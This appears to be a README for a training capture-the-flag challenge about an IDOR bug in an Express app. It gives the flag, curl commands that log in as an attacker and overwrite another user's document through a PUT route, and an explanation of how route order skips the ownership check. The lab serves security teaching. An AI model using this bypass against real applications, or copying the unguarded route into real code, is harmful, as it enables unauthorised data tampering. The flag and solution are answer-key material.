# Method/Verb Bypass — Hard

**Category:** 05-idor
**Flag:** `FLAG{method_verb_bypass_hard_ok}`

## Objective

GET and DELETE share one clean ownership-checking middleware on a
sub-router — no copy-paste risk between them. PUT predates that
refactor.

## Run

```bash
./run.sh   # port 13403
```

## Curl

```bash
curl -s -X POST http://localhost:13403/register -H 'Content-Type: application/json' -d '{"username":"attacker","password":"p"}'
TOKEN=$(curl -s -X POST http://localhost:13403/login -H 'Content-Type: application/json' -d '{"username":"attacker","password":"p"}' | python3 -c "import sys,json;print(json.load(sys.stdin)['token'])")

curl -s -X PUT http://localhost:13403/api/documents/1 \
  -H "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' \
  -d '{"title":"pwned"}'
```

## The Bug

```js
app.put('/api/documents/:id', auth, (req, res) => { ... });   // 🚨 registered on `app` directly

// ...later...
app.use('/api/documents', auth, docRouter);   // GET/DELETE's shared ownership middleware lives here
```

Express matches routes in the order they're registered. The PUT route
was added earlier, directly on the app, before the GET/DELETE refactor
introduced a shared router with its own ownership middleware. A PUT
request is fully handled by the earlier route and never reaches the
router (or its middleware) at all — the "clean refactor" only protects
the methods that were refactored onto it.
